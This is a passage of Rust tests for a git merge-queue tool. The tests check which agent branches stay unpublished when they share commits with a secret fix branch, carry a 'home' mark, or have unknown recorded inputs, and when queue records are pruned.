            f.git(&["cherry-pick", &kept]);
            f.publish(branch);
        }
        f.commit("agent/apart", Some("main"), "c");
        queue_all(&f, &["agent/apart", branch]);
        leaves(&f, "agent/apart");
        stays(&f, branch, &format!("{branch} shares commits with secret/fix"));
    }
}

#[test]
fn a_mark_in_any_commit_of_an_input_keeps_it_and_what_stacks_on_it_home() {
    for merged in [false, true] {
        let f = fx();
        if merged {
            f.commit("side", Some("main"), "side");
            f.commit("agent/m", Some("main"), "m");
            f.git(&["merge", "-q", "--no-ff", "-m", "merge side\n\nmf: home", "side"]);
            f.publish("agent/m");
        } else {
            branch_saying(&f, "agent/m", "main", "m", "m\n\nmf: home");
            f.commit("agent/m", None, "m2");
        }
        f.commit("agent/a", Some("main"), "a");
        queue_all(&f, &["agent/m", "agent/a"]);
        stays(&f, "agent/m", "mf: home");
        stays(&f, "agent/a", "mf: home");
    }
}

#[test]
fn a_candidate_with_no_record_that_fits_is_judged_on_every_open_entry() {
    let f = fx();
    f.commit("agent/a", Some("main"), "a");
    f.commit("agent/b", Some("main"), "b");
    f.commit("secret/fix", Some("main"), "s");
    queue_all(&f, &["agent/a", "agent/b", "secret/fix"]);
    leaves(&f, "agent/a");
    let c = crate::store::open(&f.forge.root.dir).unwrap();
    let a = f.entry("agent/a").id;
    // A record whose base isn't the candidate's parent fits no commit.
    c.execute("UPDATE queue_inputs SET base = 'elsewhere' WHERE entry = ?1", [a]).unwrap();
    stays(&f, "agent/a", "the merge queue holds secret/fix");
    // A commit that can't be read is an error, not a candidate with no record.
    let row = "UPDATE queue_inputs SET candidate = ?1 WHERE entry = ?2";
    let sha = f.entry("agent/a").sha.unwrap();
    c.execute(row, rusqlite::params!["0000000000000000000000000000000000000001", a]).unwrap();
    assert!(crate::queue_inputs::recorded(&c, &f.bare, "r", a, "0000000000000000000000000000000000000001").is_err());
    c.execute(row, rusqlite::params![sha, a]).unwrap();
    // No record, as for a candidate an older mf built.
    c.execute("DELETE FROM queue_inputs WHERE entry = ?1", [a]).unwrap();
    stays(&f, "agent/a", "the merge queue holds secret/fix");
    // What is built on a candidate of unknown inputs has unknown inputs.
    let more = f.commit("agent/b", Some("agent/b"), "b2");
    crate::store::set_merger_head(&c, "r", "refs/heads/agent/b", &more).unwrap();
    step(&f.forge).unwrap();
    stays(&f, "agent/b", "the merge queue holds secret/fix");
}

#[test]
fn an_input_that_has_landed_keeps_no_later_candidate_home() {
    let f = fx();
    branch_saying(&f, "agent/m", "main", "m", "m\n\nmf: home");
    f.commit("agent/a", Some("main"), "a");
    f.commit("secret/fix", Some("main"), "s");
    queue_all(&f, &["agent/m", "agent/a"]);
    stays(&f, "agent/a", "mf: home");
    let landed = f.entry("agent/m").sha.unwrap();
    f.git(&["--git-dir", f.bare.to_str().unwrap(), "update-ref", "refs/heads/main", &landed]);
    leaves(&f, "agent/a");
}

#[test]
fn a_record_goes_only_when_its_entry_and_every_run_of_the_candidate_are_gone() {
    let f = fx();
    f.commit("agent/a", Some("main"), "a");
    queue_all(&f, &["agent/a"]);
    let c = crate::store::open(&f.forge.root.dir).unwrap();
    let e = f.entry("agent/a");
    let sha = e.sha.clone().unwrap();
    let rows = || c.query_row("SELECT count(*) FROM queue_inputs WHERE entry = ?1", [e.id], |r| r.get::<_, i64>(0)).unwrap();
    let prune = || {
        let source = crate::queue_inputs::Source { git_ref: "refs/heads/agent/z".into(), head: sha.clone(), candidate: sha.clone() };
        crate::queue_inputs::record(&c, "r", e.id + 1000, &sha, &sha, source, None).unwrap();
    };
    assert_eq!(rows(), 1);
    c.execute("DELETE FROM merge_queue WHERE id = ?1", [e.id]).unwrap();
    assert!(crate::store::spool_holds(&c, "r", &sha).unwrap(), "the step spooled its run");
    prune();
    assert_eq!(rows(), 1, "a waiting run can still ask");
    c.execute("DELETE FROM spool", []).unwrap();
    prune();
    assert_eq!(rows(), 0);
}
